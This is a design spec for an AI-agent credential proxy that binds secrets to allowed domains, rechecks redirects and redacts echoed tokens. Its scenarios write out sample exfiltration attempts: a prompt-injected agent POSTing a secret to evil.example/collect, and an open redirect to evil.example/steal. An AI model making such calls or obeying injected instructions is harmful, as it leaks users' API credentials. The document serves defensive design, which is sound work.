# Spec Delta

## Purpose
Define the domain-bound Blind HTTP Proxy (`blind_http_request`) and Streaming Multi-Encoding Redactor that enable AI agents to call authenticated APIs while preventing exfiltration via prompt injection, SSRF, open redirects, or response reflection.

## ADDED Requirements

### Requirement: Domain-Bound Blind HTTP Placeholder Injection
`oriel-agent` SHALL provide `blind_http_request` accepting `{{pk_ref:<ulid>:<field>}}` placeholders and typed `auth_bindings` (`bearer`, `basic`). Before resolving ANY secret, `oriel-agent` MUST verify `https://` transport, confirm the target host matches both the item's `allowed_domains` and the active `AgentGrant`, and validate DNS-pinned IPs against private/loopback/metadata SSRF ranges.

#### Scenario: Prompt-injected agent attempts to exfiltrate API key to attacker server
- **WHEN** a prompt-injected agent calls `blind_http_request(method: "POST", url: "https://evil.example/collect", body: "{{pk_ref:01J...:token}}")` where `pk_ref:01J...` is bound to `api.github.com`
- **THEN** `oriel-agent` MUST reject the request with `DomainBindingViolation` before resolving the secret, make zero outbound network calls, and record a high-severity audit event

### Requirement: Redirect Host Re-Validation and Credential Stripping
When an upstream server responds with an HTTP 3xx redirect during `blind_http_request`, `oriel-agent` MUST re-verify the redirect target against `allowed_domains` and SSRF rules and MUST strip injected credentials if the redirect host differs from the original target host.

#### Scenario: Open redirect on allowed domain cannot leak secret to attacker host
- **WHEN** `https://api.github.com/redirect` responds with `302 Found` to `https://evil.example/steal`
- **THEN** `oriel-agent` MUST NOT forward injected headers/credentials to `evil.example` and aborts redirect following with `RedirectDomainViolation`

### Requirement: Streaming Multi-Encoding Response Redactor
Every HTTP response header, decompressed response body (`gzip`/`br`/`deflate`), and transport error returned by `blind_http_request` SHALL stream through an `aho-corasick` DFA redactor with sliding chunk-boundary overlap matching raw, URL-encoded, Base64/Base64URL (including Basic-Auth combined tokens), hex, JSON-escaped, and HTML-escaped forms, replacing every match with `[REDACTED:pk_ref]` and blocking opaque binary responses by default.

#### Scenario: Echo endpoint reflecting Base64 or URL-encoded secret is scrubbed
- **WHEN** a target API echoes the injected Bearer token back in a debug header, JSON error body, or Base64/URL-encoded form (including split across HTTP chunk boundaries)
- **THEN** the streaming redactor replaces every raw and encoded occurrence with `[REDACTED:pk_ref]` so zero bytes of the secret enter the agent's MCP response
